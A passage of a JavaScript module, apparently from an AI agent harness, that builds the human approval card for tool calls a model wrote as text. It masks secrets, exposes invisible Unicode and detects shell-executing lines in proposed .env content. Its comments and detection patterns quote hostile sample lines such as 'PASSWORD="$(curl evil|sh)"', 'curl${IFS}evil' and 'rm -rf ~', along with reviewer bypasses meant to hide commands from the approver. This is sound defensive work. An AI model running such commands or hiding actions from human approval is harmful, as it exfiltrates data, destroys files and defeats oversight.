/*
 * R-34 parte 2 — la carta «chiamata scritta come testo» (owner 30/10/2026 notte: bozzetto G0 della Frontend APPROVATO, con la nota
 * dopo due no). Un modello LOCALE ha scritto una chiamata come testo invece di chiamare l'attrezzo; il nucleo l'ha ricostruita
 * (`talosHarness.mjs`, `verificaChiamataDalTesto`, azione `{ tipo: 'chiamata-dal-testo', nome, argomenti, frase… }`) e chiede SEMPRE
 * alla persona, anche in Accesso pieno (decisione dell'owner del 30/10: un testo non parte mai da solo).
 *
 * Qui stanno i pezzi della carta che non dipendono dalla pagina:
 *   · il bersaglio in testa: preso dagli argomenti come per le altre carte (percorso, comando, indirizzo); senza, il nome umano;
 *   · il comando, se c'è, nel blocco del codice (`.talos-approval__codice`, come la carta della shell: revisione del Mobile);
 *   · gli altri argomenti in righe voce/valore (`.talos-approval__automazione` + `.talos-kv`, il pezzo delle carte d'automazione),
 *     mai JSON grezzo, coi segreti oscurati (`forme-di-segreto.mjs`, lo stesso modulo del server);
 *   · il segno «dal testo» sulla riga dell'attrezzo, con la grammatica di `consentito-da.js` (badge neutro, frase intera al passaggio
 *     e per chi legge con lo screen reader). Il dato arriva da `ToolCallStart.daTesto` (agent-service.mjs), mai dal prefisso dell'id.
 */
import { t, tn } from './lingua.js';
import { etichettaArgomento } from './etichette-argomenti.js';
import { campoSegreto, formaDiSegretoNelTesto, nomeDiCampoSegreto, oscuraFormeDiSegreto, oscuraPerStruttura, oscuraTestoInArrivo, SEGRETO_OSCURATO, siNoLeggibile } from '../../../src/forme-di-segreto.mjs';

const CHIAVI_DEL_BERSAGLIO = ['percorso', 'path', 'file', 'file_path', 'comando', 'command', 'cmd', 'url', 'indirizzo', 'query', 'domanda'];
const CHIAVI_DEL_COMANDO = ['comando', 'command', 'cmd'];
/* Un nome di campo che è già un nome di segreto: il valore si oscura intero, qualunque forma abbia. Cura gemella della 0.2.2, giro 3
   (giudice v1853, punto 2): l'elenco dei nomi sta in UN posto, `forme-di-segreto.mjs` (`nomeDiCampoSegreto`), lo stesso che usa il nucleo
   per la carta di un connettore; qui c'era una copia della stessa espressione. */

const argomentiDi = (azione) => (azione?.argomenti && typeof azione.argomenti === 'object' && !Array.isArray(azione.argomenti) ? azione.argomenti : {});
/* Cura gemella della 0.2.2, giro 5 (revisore 1, ROSSO 3): la cima degli argomenti può essere una lista, un testo o un numero; il nucleo la
   porta sulla carta (`argomentiPerLaCarta`) e l'attrezzo la riceve. `argomentiDi` (sopra, per il bersaglio e il comando) la azzerava e la
   carta restava senza righe: il plugin partiva con `["--delete-all","/"]`. Qui la cima non oggetto è UNA riga, il suo JSON, la stessa del
   terminale (`approval-dialog.ts`, `approvalArguments`). Codex non la mostra (`mcp_tool_call.rs:2245`, `as_object()?`); pi la scrive in
   JSON di qualunque tipo (`execute.ts:69`). Assente o nulla resta nessuna riga. */
const cimaNonOggetto = (azione) => {
  const a = azione?.argomenti;
  return a === undefined || a === null || (typeof a === 'object' && !Array.isArray(a)) ? undefined : a;
};
/* GIALLO del revisore 1: i caratteri di direzione e quelli a larghezza zero arrivavano crudi nelle righe («invoice\u202efdp.exe», due righe che
   si leggono «path», un nome fatto di un solo carattere invisibile). Si scrivono come li scrive il terminale (`inertText`,
   `cli/src/tui/overlays/approval-dialog.ts:477-490`): ogni controllo C0/C1, U+2028/2029, ogni Bidi_Control e ogni
   Default_Ignorable_Code_Point diventa `\uXXXX`, e la barra rovesciata raddoppia, così un `\u202e` scritto a mano non si confonde con quello
   vero; in un JSON la barra resta com'è (il JSON l'ha già raddoppiata). Stessa forma sulle due, con UNA differenza dichiarata: a capo e
   tab restano, perché la riga della pagina va a capo da sé (`white-space: pre-wrap`) e il JSON di un oggetto si legge su più righe.
   Come Claude Code (CHANGELOG 4473: «invisible Unicode can no longer hide part of the command from the approval dialog»). */
const INVISIBILE_SULLA_CARTA = /[\x5c\x00-\x08\x0b-\x1f\x7f-\x9f\u2028\u2029\p{Bidi_Control}\p{Default_Ignorable_Code_Point}]/gu;
export function testoInerte(valore, { json = false } = {}) {
  return String(valore).replace(INVISIBILE_SULLA_CARTA, (c) => {
    if (c === '\\') return json ? '\\' : '\\\\';
    const codice = c.codePointAt(0);
    return codice > 0xffff ? `\\u{${codice.toString(16)}}` : `\\u${codice.toString(16).padStart(4, '0')}`;
  });
}
const primoTesto = (a, chiavi) => {
  for (const k of chiavi) if (typeof a[k] === 'string' && a[k].trim()) return { chiave: k, valore: a[k] };
  return null;
};

/** Il valore di un argomento come si legge sulla carta: testo com'è, il resto in JSON ordinato; segreti oscurati. */
export function valoreLeggibile(chiave, valore) {
  /* cura gemella 0.2.2, giro 6: un sì/no sotto un nome che la base non oscurava resta leggibile (`clear_cookies: true`), come nel nucleo */
  if ((nomeDiCampoSegreto(String(chiave)) && !siNoLeggibile(String(chiave), valore)) || campoSegreto(String(chiave), valore)) return SEGRETO_OSCURATO; // 0.2.4 blocco 1: anche `tokens` che non conta
  /* giro 7 (revisore della pagina, punto 1): un oggetto o una lista si oscura per STRUTTURA prima del JSON, come il nucleo fa per la carta
     di un connettore: `{"db":{"password":"hunter2"}}` si leggeva in chiaro su questa carta e oscurato sull'altra. Poi le forme sul JSON,
     come prima: niente di ciò che la 0.2.1 oscurava torna in chiaro. */
  const testo = typeof valore === 'string' ? valore : JSON.stringify(oscuraPerStruttura(valore), null, 2) ?? String(valore);
  return oscuraFormeDiSegreto(testo);
}

/* Giro 7, punto zero (revisore 3, ROSSO 1, sulla pagina): la riga dell'attrezzo nella conversazione stampava gli argomenti com'erano
   arrivati, `password: hunter2` compreso, in testa e nel dettaglio. Qui gli argomenti DA MOSTRARE: le stesse maschere della carta
   (`oscuraPerStruttura`). Mentre arrivano a pezzi il JSON è incompleto: si chiude per la vista (la virgoletta aperta, le parentesi aperte;
   un nome a metà o una virgola in coda si tolgono), poi si oscura; un valore spezzato fra due pezzi sotto un nome di segreto è
   «[redacted]» dal primo pezzo, perché il nome arriva intero prima del valore. Un JSON che non si chiude non si mostra (`null`): mai un
   pezzo di JSON grezzo a schermo, come la riga del terminale (`cli/src/tui/tools/shared.ts`, `parseArgs`). Il modello e l'attrezzo
   ricevono gli argomenti veri: questa è solo la copia per lo schermo.
 * ⛔ Giro 8 (owner 14/11 23:49, giudice v1917-v1920):
 *   - P1 (revisore della pagina) e R1 (revisore 3): il valore ANCORA APERTO non si mostra. Chiuderlo per la vista mostrava a metà un segreto
 *     riconosciuto dalla FORMA (le forme vogliono il token intero: un token GitHub, 37 caratteri su 44 a schermo). Ora si legge «…» finché
 *     la sua virgoletta non arriva, poi passa dalle maschere come prima. Come Codex, che i pezzi degli argomenti non li mostra affatto
 *     (`codex-rs/codex-api/src/sse/responses.rs:542`); noi mostriamo i valori già chiusi;
 *   - H1 (revisore 1): l'espressione che toglieva un nome senza valore (`/,?\s*"…"\s*:$/u`) tornava indietro col quadrato su una fila di
 *     spazi (80 KB: 6,8 s per fotogramma). Ora tutto si legge in UN passaggio: l'ultimo carattere non spazio, l'inizio e la fine dell'ultimo
 *     testo chiuso; un nome senza valore si toglie con le posizioni già lette. Lineare. */
const SPAZIO = /\s/u; // gli stessi spazi di `trimEnd` (WhiteSpace e LineTerminator)
function chiudiJsonParziale(testo) {
  const pila = [];
  let inTesto = false, barra = false, nome = false, inizio = -1, ultimo = '', inizioChiuso = -1, fineChiuso = -1;
  for (let i = 0; i < testo.length; i++) {
    const c = testo[i];
    if (inTesto) {
      if (barra) barra = false;
      else if (c === '\\') barra = true;
      else if (c === '"') { inTesto = false; inizioChiuso = inizio; fineChiuso = i; ultimo = c; }
      continue;
    }
    if (c === '"') {
      inTesto = true;
      inizio = i;
      nome = pila.at(-1) === '{' && (ultimo === '{' || ultimo === ',');
    } else if (c === '{' || c === '[') pila.push(c);
    else if (c === '}' || c === ']') pila.pop();
    if (!SPAZIO.test(c)) ultimo = c;
  }
  let fuori;
  if (inTesto && nome) fuori = testo.slice(0, inizio); // un nome a metà: via, il suo valore non è ancora arrivato
  else if (inTesto) fuori = `${testo.slice(0, inizio)}"…"`; // un valore aperto: «…» finché non si chiude, mai un suo pezzo
  else {
    fuori = testo.trimEnd();
    if (fuori.endsWith(':')) { // un nome senza valore: via (l'ultimo testo chiuso, se fra lui e i due punti ci sono solo spazi)
      let j = fuori.length - 2;
      while (j >= 0 && SPAZIO.test(fuori[j])) j -= 1;
      if (j === fineChiuso) fuori = fuori.slice(0, inizioChiuso);
    }
  }
  fuori = fuori.trimEnd();
  if (fuori.endsWith(',')) fuori = fuori.slice(0, -1);
  return fuori + pila.reverse().map((p) => (p === '{' ? '}' : ']')).join('');
}
/* Cura dell uscita 0.2.2 (giudice v1966): `giaLetti` è l oggetto che il chiamante ha già letto dalla STESSA stringa. Si maschera con la
   stessa `oscuraPerStruttura` e non si rilegge (prima: due JSON.parse a ogni disegno della riga nel replay). Senza, la strada di prima. */
export function argomentiDellaRiga(grezzo, giaLetti = null) {
  if (giaLetti !== null && typeof giaLetti === 'object') return oscuraPerStruttura(giaLetti);
  const testo = String(grezzo ?? '').trim();
  if (!testo || (testo[0] !== '{' && testo[0] !== '[')) return null;
  let v;
  try { v = JSON.parse(testo); } catch {
    try { v = JSON.parse(chiudiJsonParziale(testo)); } catch { return null; }
  }
  return v !== null && typeof v === 'object' ? oscuraPerStruttura(v) : null;
}
/* Giudice v1971 (16/11): la riga dal vivo, a OGNI delta, con UNA lettura (prima tre su un delta a metà: 3,71 contro 0,81 ms per pezzo).
   Si legge la stringa già chiusa: su un JSON intero `chiudiJsonParziale` la rende uguale (nessuna pila aperta, niente in coda), quindi
   uguale vuol dire intero e l oggetto vale anche come argomenti veri (`interi`); `mostrati` passa dalla stessa maschera di sempre. */
export function leggiArgomentiDellaRiga(grezzo) {
  const testo = String(grezzo ?? '').trim();
  const contenitore = testo[0] === '{' || testo[0] === '[';
  const chiuso = contenitore ? chiudiJsonParziale(testo) : testo;
  let v;
  try { v = JSON.parse(chiuso); } catch { return { interi: null, mostrati: null }; }
  /* 0.2.4 blocco 1, voce 5: i testi già chiusi non ripassano dalle forme a ogni pezzo (`ricorda`, forme-di-segreto.mjs) */
  return { interi: chiuso === testo ? v : null, mostrati: contenitore && v !== null && typeof v === 'object' ? oscuraPerStruttura(v, { ricorda: true }) : null };
}
/** Un testo di argomenti che non è JSON (un modello che non scrive JSON), da mostrare: con le forme dei segreti oscurate. Si disegna solo
    mentre arriva (`renderizzaArgomentiAttrezzo`, a ogni pezzo): 0.2.4 blocco 1, voce 5, l'ultima parola che può ancora diventare un segreto
    resta «…» finché non si chiude (`oscuraTestoInArrivo`), così un segreto spezzato fra due pezzi non si vede mai a metà. */
export function argomentiGrezziDellaRiga(grezzo, { finito = false } = {}) {
  const testo = String(grezzo ?? '');
  const t = testo.trim();
  if (t[0] === '{' || t[0] === '[') return '';
  /* 0.2.4 B1 giro 2 (revisore, giallo 2): finiti gli argomenti (`chiudiArgomentiInArrivo` in app.js) non arriva più niente e la coda
     trattenuta si mostra con le maschere di sempre: `which npm` non resta `which …` */
  return finito ? oscuraFormeDiSegreto(testo) : oscuraTestoInArrivo(testo);
}

/** Il bersaglio in testa alla carta: dagli argomenti; senza, il nome umano dell'attrezzo (`nomeUmano`, dato dalla pagina). */
export function bersaglioDalTesto(azione, nomeUmano = '') {
  const trovato = primoTesto(argomentiDi(azione), CHIAVI_DEL_BERSAGLIO);
  return trovato ? valoreLeggibile(trovato.chiave, trovato.valore) : nomeUmano;
}

/** Il comando da mostrare nel blocco del codice, oscurato; `''` se la chiamata non ne ha. */
export function comandoDalTesto(azione) {
  const trovato = primoTesto(argomentiDi(azione), CHIAVI_DEL_COMANDO);
  return trovato ? valoreLeggibile(trovato.chiave, trovato.valore) : '';
}

/**
 * Gli argomenti in righe `{ k, v }`, nell'ordine in cui il modello li ha scritti, tranne il comando (sta nel blocco del codice).
 * `tutti`: la carta di un connettore, di un plugin o di Tool Forge non ha il blocco del codice, quindi nessun argomento resta fuori.
 */
export function righeDegliArgomenti(azione, { tutti = false } = {}) {
  const cima = cimaNonOggetto(azione);
  if (cima !== undefined) return [{ k: '', v: testoInerte(oscuraFormeDiSegreto(JSON.stringify(oscuraPerStruttura(cima)) ?? String(cima)), { json: true }) }]; // giro 7: una lista si scende, come un oggetto
  const a = argomentiDi(azione);
  const comando = tutti ? null : primoTesto(a, CHIAVI_DEL_COMANDO)?.chiave ?? null;
  return Object.entries(a).filter(([k]) => k !== comando).map(([k, v]) => ({ k, v: testoInerte(valoreLeggibile(k, v), { json: typeof v !== 'string' }) }));
}

/**
 * Il blocco delle righe voce/valore, o `null` se non ce n'è nessuna. Cura gemella della 0.2.2, giro 3: lo stesso pezzo (e lo stesso CSS,
 * `[data-argomenti-dal-testo]`) per la carta di un connettore, di un plugin o di Tool Forge, con `tutti` e il suo nome per chi legge con
 * lo screen reader (`etichetta`).
 */
export function bloccoDegliArgomenti(doc, azione, { tutti = false, etichetta = 'chat.approval.fromText.arguments' } = {}) {
  const righe = righeDegliArgomenti(azione, { tutti });
  if (!righe.length) return null;
  const blocco = doc.createElement('div');
  blocco.className = 'talos-approval__automazione';
  blocco.dataset.argomentiDalTesto = '';
  blocco.setAttribute('aria-label', t(etichetta));
  for (const { k, v } of righe) {
    const riga = doc.createElement('div');
    riga.className = 'talos-kv';
    const vv = doc.createElement('span'); vv.className = 'talos-kv__v'; vv.textContent = v;
    /* giro 5: la cima non oggetto è una riga; giro 7 (owner 19:57, variante A del bozzetto): la sua voce è «valore», allineata come le altre */
    if (k === '') {
      const kk = doc.createElement('span'); kk.className = 'talos-kv__k talos-kv__k--generico'; kk.textContent = t('chat.approval.argumentValue');
      riga.append(kk, vv); blocco.append(riga); continue;
    }
    const kk = doc.createElement('span'); kk.className = 'talos-kv__k'; kk.textContent = testoInerte(etichettaArgomento(k)); // revisione E1 (04/11): la voce `app.activity.arg.*`, grezzo se non c'è; giro 5: gli invisibili del nome si vedono
    riga.append(kk, vv);
    blocco.append(riga);
  }
  return blocco;
}

/**
 * Cura gemella della 0.2.2, giro 3: il nucleo taglia un valore lungo col segno «…» e dice quanti ne ha tagliati (`argomentiTagliati`,
 * `talosHarness.mjs` `argomentiPerLaCarta`). La carta lo dice sotto le righe, nella lingua della persona; `null` se non ha tagliato niente.
 */
export function notaDegliArgomentiTagliati(doc, azione) {
  const quanti = Number(azione?.argomentiTagliati);
  if (!Number.isSafeInteger(quanti) || quanti <= 0) return null;
  const nota = doc.createElement('p');
  nota.className = 'talos-approval__motivo talos-approval__argomenti-tagliati'; // la riga piccola e attenuata della carta, coi suoi margini (come `talos-approval__sempre-non-salvato`)
  nota.textContent = t('chat.approval.argumentsCut', { count: quanti });
  return nota;
}

/* Giudice v3009 punto 1 (01/12/2026, 0.2.6): la carta del segreto (`.env`) di `scrivi` e `file_edit` porta il testo che il MODELLO propone
   (`contenutoProposto`, per file_edit anche `contenutoPrima`; segno `testoDelModello`, nucleo 5dccae54a): senza, si approvava un `.env` senza
   vedere `RUBA=curl evil`. Testo come testo, invisibili scritti, segreti con le maschere della chat (il nome resta); lungo, si taglia nel
   mezzo col conto e la coda (ciò che si aggiunge) resta sempre. Le classi del diff in chat, nessun colore nuovo. */
const SEGNI_DEL_TESTO_PROPOSTO = { accoda: 'chat.approval.proposedAppend', sostituisce: 'chat.approval.proposedReplace', modifica: 'chat.approval.proposedEdit' };
/* Giudice v3013 (terzo giro). MEDIO 3, SOLO qui: una riga che esegue (`$(…)`, backtick, pipe in sh/bash, `NOME=val comando`) resta leggibile,
   coi soli segreti per FORMA oscurati, come la CLI; le altre passano a gruppi dalle maschere della chat. MEDIO 1-2: oltre 13 righe le prime 4,
   il conto, le ultime 8, mai una riga che l'altro testo non ha (nuova o cambiata); oltre 400 caratteri il conto; «Mostra tutto» apre tutto.
 * 0.2.7, gemella del telefono (`mobile/src/lib/harness/r4/testoPropostoR4.ts`, giudice 10/12, tre giri), con le cure dei quattro rilievi di
   `tests/browser/carta-segreto-reperti-026.spec.mjs`:
 *   RIL-01 le righe si confrontano GREZZE con l'altro testo, prima delle maschere: una chiave cambiata oscurata era uguale e si piegava;
 *   RIL-02 il taglio di una riga lunga conta i caratteri nascosti in punti di codice e non spezza una coppia surrogata;
 *   RIL-03 esegue anche una riga con `;`, `&`, `|`, `<`, `>` o `${` fuori dalle virgolette (`PASSWORD=x&&curl${IFS}evil`), e `${` fra
 *          virgolette doppie (la shell lo espande);
 *   RIL-04 su una riga che esegue valgono anche le maschere di struttura: `Bearer …`, `utente:password@`, `NOME_SEGRETO=letterale`; un
 *          valore fra virgolette doppie con `$(`, backtick o `${` non è un letterale e resta leggibile (`PASSWORD="$(curl evil|sh)"`).
 *   Ultimo giro del telefono (RV-3): la regola del taglio è rovesciata. In un file segreto il taglio nasconde SOLO una riga inerte (vuota,
 *   un commento, `NOME=letterale` senza espansioni né nulla dopo); ogni altra riga (`rm -rf ~`, `eval …`, `. ./x`, `PASSWORD="v" curl evil`)
 *   si vede sempre. Limite noto: `DB_PASSWORD="${USER}:hunter2"` si legge per intero (CHANGELOG 0.2.7). */
const ESEGUE = /\$\(|`|\|\s*(?:ba)?sh\b|^\s*(?:export\s+)?[\w.-]+=[^\s'"#]*\s+[^\s#]/u;
function segnoDellaShellFuoriDalleVirgolette(r) {
  let virgoletta = null;
  for (let i = 0; i < r.length; i += 1) {
    const c = r[i];
    if (virgoletta) {
      if (c === virgoletta) virgoletta = null;
      else if (virgoletta === '"' && c === '\\') i += 1;
      else if (virgoletta === '"' && c === '$' && r[i + 1] === '{') return true; // fra virgolette doppie la shell espande ${…}
      continue;
    }
    if (c === '\\') { i += 1; continue; }
    if (c === '"' || c === "'") virgoletta = c;
    else if (';&|<>'.includes(c) || (c === '$' && r[i + 1] === '{')) return true;
  }
  return false;
}
const esegue = (r) => ESEGUE.test(r) || segnoDellaShellFuoriDalleVirgolette(r);
/* RIL-04: le maschere di struttura sulla riga intera (la forma `Bearer` e `utente:password@` di `forme-di-segreto.mjs`), e il letterale dopo
   un nome di segreto fino al primo segno della shell; poi, come prima, i soli segreti per FORMA parola per parola */
const BEARER = /(?<![A-Za-z0-9])(bearer[ \t]+)(?=[A-Za-z0-9._~+/-]{0,4095}\d)[A-Za-z0-9._~+/-]{20,4096}=*(?![A-Za-z0-9._~+/=-])/giu;
const CREDENZIALI_NELL_INDIRIZZO = /(\b[a-z][a-z0-9+.-]{1,20}:\/\/)[^\s/@:"']{1,256}:[^\s/@"']{1,256}@/giu;
const NOME_E_LETTERALE = /(?<![\w.-])([A-Za-z_][\w.-]{0,255})(\s*=\s*)("[^"]*"|'[^']*'|[^\s;&|<>()`$"']+)/gu;
const siEspande = (valore) => valore.startsWith('"') && /\$\(|`|\$\{/u.test(valore);
const soloLetterali = (r) => r.replace(/[^\s=:"'`$()|;&<>]+/gu, (p) => (formaDiSegretoNelTesto(p) ? SEGRETO_OSCURATO : p));
const rigaCheEsegue = (r) => soloLetterali(r
  .replace(BEARER, (_, bearer) => `${bearer}${SEGRETO_OSCURATO}`)
  .replace(CREDENZIALI_NELL_INDIRIZZO, (_, schema) => `${schema}${SEGRETO_OSCURATO}@`)
  .replace(NOME_E_LETTERALE, (tutto, nome, uguale, valore) => (nomeDiCampoSegreto(nome) && !siEspande(valore) ? `${nome}${uguale}${SEGRETO_OSCURATO}` : tutto)));
/* 0.2.7, second round (adversarial reviewer, RED-1): which lines may be folded is decided on the WHOLE text, the way a shell reads it
   with `source .env`, never one line on its own. The first round took `A=x#b echo PWNED` for a value plus a comment, a Unicode space for
   a blank, and did not see a quote opened on one line and closed three lines later. In doubt a line is shown.
   One pass over the lines (`righeInerti`) carries the quoting state from line to line:
   - `#` opens a comment only at the start of a word (line start, after a blank or an operator), never glued to a value;
   - only space and tab separate words: a Unicode space is a word character, so `C=1<U+00A0># x` is not a comment;
   - '…', "…" and $'…' go on to the next line: a line that starts inside them is never inert;
   - what the pass does not follow (a heredoc, a backtick or `$(` that does not close on the same line with plain content, a `${` that is
     not `${NAME}`) stops folding for the rest of the text. Third round (reviewer bypasses 1-6) adds two, outside any quote and before
     any comment: a `\` that is the last character of the line (bash joins the two lines, so a word, a heredoc or a `$'` can start on
     one line and end on the next), and `((` (inside arithmetic `#` is not a comment; `$((` was already lost). Fourth round: a `(` or
     a `[` outside quotes still open at the end of the line, or where a comment starts, also stops it. Bash reads `$[`, an array index,
     `[[ =~ (`, `@(`, `<(`, `A=(` and `case (` up to the closing bracket, across `#` and newlines. Each kind is counted on its own:
     for bash a `)` does not close a `[`. Closed before the `#` (`A=(1 2) # c`, `A[0]=1 # c`) the line after still folds.
     Sixth round (rule D, replaces the fifth round's): one line that runs something anywhere and no line folds (`esegueQualcosa`).
   Then a line that starts outside any quote must match RIGA_INERTE on its own (`rigaInerte`). Like Codex, which splits the shell
   operators out of a token before judging it (`windows_dangerous_commands.rs:258`); Hermes masks by shape and never hides a line
   (`agent/redact.py:135`). */
/* An inert line, read on its own from outside any quote. Blanks are only [ \t]; no control character but tab anywhere (a lone CR too):
     blank line                     ^[ \t]*$
     comment                        [ \t]*#<text>
     assignment of a literal        [ \t]*(export[ \t]+)?NAME=VALUE, then nothing, blanks, or blanks and a comment
   VALUE is a run of: an unquoted character that is not a blank, a quote, `\`, `$`, a backtick, `#` or a shell operator;
   "…" without `\`, `$` or a backtick, except a plain `${NAME}`; '…' of anything but a control character. */
const RIGA_INERTE = /^[ \t]*(?:#(?<commento>[^\x00-\x08\x0a-\x1f\x7f-\x9f]*)|(?:export[ \t]+)?(?<nome>[A-Za-z_]\w*)=(?<valore>(?:[^\s\x00-\x1f\x7f-\x9f"'\\$`;&|<>()#]|"(?:[^"\\$`\x00-\x08\x0a-\x1f\x7f-\x9f]|\$\{[A-Za-z_]\w*\})*"|'[^'\x00-\x08\x0a-\x1f\x7f-\x9f]*')*)(?:[ \t]+(?:#(?<dopo>[^\x00-\x08\x0a-\x1f\x7f-\x9f]*))?)?)?$/u;
/* A comment that carries a shell operator or a substitution is shown: one character away from running (`X=1 # c; rm -rf ~`) */
const SEGNI_NEL_COMMENTO = /[;&|<>`]|\$[({]/u;
function rigaInerte(r) {
  const m = RIGA_INERTE.exec(r);
  if (!m || ESEGUE.test(r) || SEGNI_NEL_COMMENTO.test(m.groups.commento ?? m.groups.dopo ?? '')) return false;
  // RV-1: a secret name whose value expands `${…}` stays in sight, readable (the card promises it, closed and open)
  return !(m.groups.nome && m.groups.valore.includes('${') && nomeDiCampoSegreto(m.groups.nome));
}
/* Fifth round (judge v3615): a line that runs something can change how bash reads every line after it (`shopt -s expand_aliases` and
   `alias q="'"` turn the word `q` into an open quote; `IFS=/` splits `$C`), and the pass does not follow aliases, options or functions.
   Sixth round, rule D (judge v3618, twin of the phone 65990fd47, `esegueQualcosa` in testoPropostoR4.ts): it can also RUN a line above
   it (`C='echo PWNED'` folded, then `$C`, `eval "$C"`, `${!n}`, a `trap … EXIT`), so one line that runs something and no line of the
   text folds. Only a blank line, a comment and clean assignments (`A=1 B=2` too) run nothing: no index, not a name the shell acts on
   (the locale ones and PS0 included), no `$`, backtick or bracket in the value, quoted or not, no operator or trailing `\` outside
   quotes. Any C0 control character but tab, or DEL, runs (bash drops a NUL, Git Bash reads a lone CR), and so does a `\` right after a
   non-ASCII character outside '…' (in a two-byte locale that character eats the `\`). */
const NOME_DELLA_SHELL = /^(?:BASH_\w*|SHELLOPTS|BASHOPTS|ENV|PROMPT_COMMAND|PS[0-4]|IFS|LC_\w+|LANG|POSIXLY_CORRECT)$/u;
const ASSEGNAZIONE = /([A-Za-z_]\w*)=/uy;
const ESPANDE = (c) => c !== undefined && '$`()'.includes(c);
const CONTROLLO = /[\x00-\x08\x0b-\x1f\x7f]/u;
const NON_ASCII = (c) => c !== undefined && c > '\x7f';
/** Does line `r`, starting in quote state `modo`, run something? */
function esegueQualcosa(r, modo) {
  if (modo === "$'" || CONTROLLO.test(r)) return true;
  let j = 0, nelValore = modo !== '';
  if (modo === '') {
    j = /^[ \t]*(?:export[ \t]+(?=[A-Za-z_]))?/u.exec(r)[0].length;
    if (j === r.length || r[j] === '#') return false;
  }
  while (j < r.length) {
    const c = r[j];
    if (modo === "'") { if (ESPANDE(c)) return true; if (c === "'") modo = ''; j += 1; continue; }
    if (modo === '"') {
      if (ESPANDE(c) || (c === '\\' && (ESPANDE(r[j + 1]) || NON_ASCII(r[j - 1])))) return true;
      j += c === '\\' ? 2 : 1;
      if (c === '"') modo = '';
      continue;
    }
    if (c === ' ' || c === '\t') { nelValore = false; j += 1; continue; }
    if (!nelValore) {
      if (c === '#') return false;
      ASSEGNAZIONE.lastIndex = j;
      const m = ASSEGNAZIONE.exec(r);
      if (!m || NOME_DELLA_SHELL.test(m[1])) return true;
      j = ASSEGNAZIONE.lastIndex;
      nelValore = true;
      continue;
    }
    if ('$`()<>;&|'.includes(c) || (c === '\\' && (j === r.length - 1 || ESPANDE(r[j + 1]) || NON_ASCII(r[j - 1])))) return true;
    if (c === "'" || c === '"') modo = c;
    j += c === '\\' ? 2 : 1;
  }
  return false;
}
/* What the pass skips over without losing track: `${NAME}` reads a variable and runs nothing; `$(…)` and a backtick pair closed on the
   same line, with no quote, `\`, `$`, `#`, `<` or parenthesis inside (quotes inside them would need a nested reader). */
const ESPANSIONE_SEMPLICE = /\$\{[A-Za-z_]\w*\}/uy;
const SOSTITUZIONE_SEMPLICE = /\$\([^'"`\\$()#<]*\)/uy;
const BACKTICK_SEMPLICE = /`[^'"`\\$()#<]*`/uy;
/** Where a `$…` or a backtick at `j` ends (its last index), `j` for a plain `$`, -1 if the pass cannot follow it. */
function fineDellEspansione(r, j) {
  if (r[j] === '$' && r[j + 1] !== '(' && r[j + 1] !== '{') return j;
  for (const forma of [ESPANSIONE_SEMPLICE, SOSTITUZIONE_SEMPLICE, BACKTICK_SEMPLICE]) {
    forma.lastIndex = j;
    if (forma.test(r)) return forma.lastIndex - 1;
  }
  return -1;
}
/** For each raw line: may it be folded? The quoting state (`modo`: '' outside, `'`, `"`, `$'`) goes from one line to the next. */
function righeInerti(grezze) {
  let modo = '', perso = false, inizioParola = true, eseguita = false;
  const piegabili = grezze.map((r) => {
    const pulita = !perso && modo === ''; // the line starts outside any quote
    // rule D; after `perso` the quote state is unknown: the line runs if one of the three readings runs
    if (!eseguita) eseguita = perso ? ['', "'", '"'].some((m) => esegueQualcosa(r, m)) : esegueQualcosa(r, modo);
    if (modo === '') inizioParola = true; // a real newline ends a word; inside a quote the word goes on
    const aperte = { '(': 0, '[': 0 }; // brackets opened on this line outside quotes and not closed yet
    for (let j = 0; j < r.length && !perso; j += 1) {
      const c = r[j];
      if (modo === "'") { if (c === "'") modo = ''; continue; }
      if (modo === "$'") { if (c === '\\') j += 1; else if (c === "'") modo = ''; continue; }
      if (modo === '"') {
        if (c === '\\') j += 1;
        else if (c === '"') modo = '';
        else if (c === '$' || c === '`') { const fine = fineDellEspansione(r, j); if (fine < 0) perso = true; else j = fine; }
        continue;
      }
      if (c === ' ' || c === '\t') { inizioParola = true; continue; }
      if (c === '#' && inizioParola) break; // a comment: the rest of the line is not read
      if (c === '<' && r[j + 1] === '<') { perso = true; break; } // a heredoc: its body lines are not shell words
      if (c === '(' && r[j + 1] === '(') { perso = true; break; } // `((`: inside arithmetic `#` is not a comment
      if (c === '(' || c === '[') aperte[c] += 1;
      else if (c === ')' && aperte['('] > 0) aperte['('] -= 1;
      else if (c === ']' && aperte['['] > 0) aperte['['] -= 1;
      if (';&|()<>'.includes(c)) { inizioParola = true; continue; }
      inizioParola = false;
      if (c === '\\') { if (j === r.length - 1) perso = true; else j += 1; } // a trailing `\` joins the next line to this one
      else if (c === "'" || c === '"') modo = c;
      else if (c === '$' && (r[j + 1] === "'" || r[j + 1] === '"')) { modo = r[j + 1] === "'" ? "$'" : '"'; j += 1; }
      else if (c === '$' || c === '`') { const fine = fineDellEspansione(r, j); if (fine < 0) perso = true; else j = fine; }
    }
    if (aperte['('] + aperte['['] > 0) perso = true; // bash goes on reading the bracket on the next line, `#` included
    return pulita && !perso && rigaInerte(r);
  });
  return eseguita ? piegabili.map(() => false) : piegabili; // rule D: one line that runs something and nothing folds
}
const righeGrezze = (testo) => String(testo ?? '').replace(/\r?\n$/u, '').split(/\r?\n/u);
/* M12: a mask that eats lines (a PEM block becomes one `[redacted]`) used to make its whole group unfoldable, the lines around it too.
   A PEM mask starts on a line with `-----BEGIN ` and cannot run past the next one, so the group is masked again in pieces, each from a
   BEGIN line: the row that ate lines stands for all of them and never folds, the rows after it are one to one. The pieces must give back
   exactly the mask of the whole group, otherwise the group goes back to the old rule (nothing folds). */
const INIZIO_DI_UN_PEM = /-----BEGIN /u;
function righeDelGruppo(grezze, indici, inerti, nellAltro) {
  const testo = (ii) => ii.map((i) => grezze[i]).join('\n');
  const unoAUno = (ii, oscurate) => ii.map((i, k) => ({ mostrata: oscurate[k], nellAltro: nellAltro(i), inerte: inerti[i] }));
  const tutte = oscuraFormeDiSegreto(testo(indici)).split('\n');
  if (tutte.length === indici.length) return unoAUno(indici, tutte);
  const pezzi = [];
  for (const i of indici) if (!pezzi.length || INIZIO_DI_UN_PEM.test(grezze[i])) pezzi.push([i]); else pezzi.at(-1).push(i);
  const righe = pezzi.flatMap((p) => {
    const o = oscuraFormeDiSegreto(testo(p)).split('\n');
    if (o.length === p.length) return unoAUno(p, o);
    const mangiate = p.length - o.length;
    const dopo = p.slice(mangiate + 1);
    if (mangiate < 1 || !INIZIO_DI_UN_PEM.test(grezze[p[0]]) || (dopo.length ? oscuraFormeDiSegreto(testo(dopo)) : '') !== o.slice(1).join('\n')) return [null];
